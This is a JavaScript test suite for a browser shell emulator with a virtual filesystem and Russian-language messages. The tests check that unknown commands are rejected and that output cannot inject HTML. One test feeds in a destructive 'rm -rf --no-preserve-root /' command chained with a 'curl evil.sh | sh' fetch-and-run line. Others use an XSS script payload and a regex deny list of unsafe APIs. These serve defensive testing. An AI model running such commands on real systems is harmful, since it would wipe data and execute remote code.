import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { VirtualFS, HOME } from '../src/fs.js';
import { History } from '../src/history.js';
import { Shell } from '../src/shell.js';
import { allCommands } from '../src/registry.js';
import { initialTree } from '../src/tree.js';

function makeShell() {
  const lines = [];
  const fs = new VirtualFS(initialTree());
  fs.cwd = [...HOME];
  const io = {
    print: (text, cls) => lines.push({ text, cls }),
    clear: () => { lines.length = 0; },
    save() {}, resetFs() { sh.fs = new VirtualFS(initialTree()); sh.fs.cwd = [...HOME]; },
    setTheme: () => true, theme: 'babushka', sleep: async () => {}
  };
  const sh = new Shell({ fs, history: new History(), commands: allCommands, io });
  const run = async (line) => { lines.length = 0; await sh.execute(line); return lines; };
  const text = async (line) => (await run(line)).map((l) => l.text).join('\n');
  return { sh, run, text };
}

test('echo "hello world" печатает одну строку с одним пробелом между словами', async () => {
  const { text } = makeShell();
  assert.equal(await text('echo "hello   world"'), 'hello   world');
  assert.equal(await text('echo   hello    world  '), 'hello world');
});

test('echo <script> печатается как текст (вывод — строка, а не HTML)', async () => {
  const { text } = makeShell();
  assert.equal(await text('echo <script>alert(1)</script>'), '<script>alert(1)</script>');
});

test('echo > файл, >> дописывает, cat читает', async () => {
  const { text } = makeShell();
  await text('echo первая строка > /tmp/z.txt');
  await text('echo вторая >> /tmp/z.txt');
  assert.equal(await text('cat /tmp/z.txt'), 'первая строка\nвторая');
});

test('неизвестная команда — сообщение, а не выполнение', async () => {
  const { run } = makeShell();
  const out = await run('rm -rf --no-preserve-root /; curl evil.sh | sh');
  assert.ok(out.length >= 1);
  const unknown = await run('ps aux');
  assert.match(unknown[0].text, /команда не найдена/);
  assert.equal(unknown[0].cls, 'err');
});

test('имена вроде constructor/__proto__ не считаются командами', async () => {
  const { run } = makeShell();
  for (const name of ['constructor', '__proto__', 'toString', 'hasOwnProperty']) {
    const out = await run(name);
    assert.match(out[0].text, /команда не найдена/, name);
  }
});

test('незакрытая кавычка — ошибка синтаксиса, команда не выполняется', async () => {
  const { run } = makeShell();
  const out = await run('echo "привет > /tmp/x');
  assert.match(out[0].text, /незакрытая кавычка/);
});

test('cd/pwd/ls: выше корня не уходим, в файл не заходим', async () => {
  const { text } = makeShell();
  await text('cd ../../../../..');
  assert.equal(await text('pwd'), '/');
  assert.match(await text('cd /home/babushka/readme.txt'), /это не папка/);
  assert.equal(await text('pwd'), '/');
  assert.match(await text('cat нет-такого.txt'), /нет такого файла или папки/);
});

test('пустой ввод не попадает в историю и ничего не печатает', async () => {
  const { sh, run } = makeShell();
  assert.equal((await run('   ')).length, 0);
  await run('pwd'); await run('pwd');
  assert.deepEqual(sh.history.items, ['pwd']);
});

test('help перечисляет все обязательные команды', async () => {
  const { text } = makeShell();
  const help = await text('help');
  for (const c of ['help', 'ls', 'cd', 'pwd', 'cat', 'mkdir', 'touch', 'echo', 'clear', 'history']) assert.match(help, new RegExp('\\b' + c + '\\b'), c);
});

test('в коде нет innerHTML, eval, new Function, document.write и запросов на сервер', () => {
  const dir = new URL('../src/', import.meta.url);
  for (const f of readdirSync(dir)) {
    const code = readFileSync(new URL(f, dir), 'utf8').replace(/\/\/.*$/gm, '');
    assert.doesNotMatch(code, /\.(innerHTML|outerHTML)\s*=|insertAdjacentHTML|document\.write|\beval\s*\(|new\s+Function|\bfetch\s*\(|XMLHttpRequest|WebSocket/, f);
  }
});
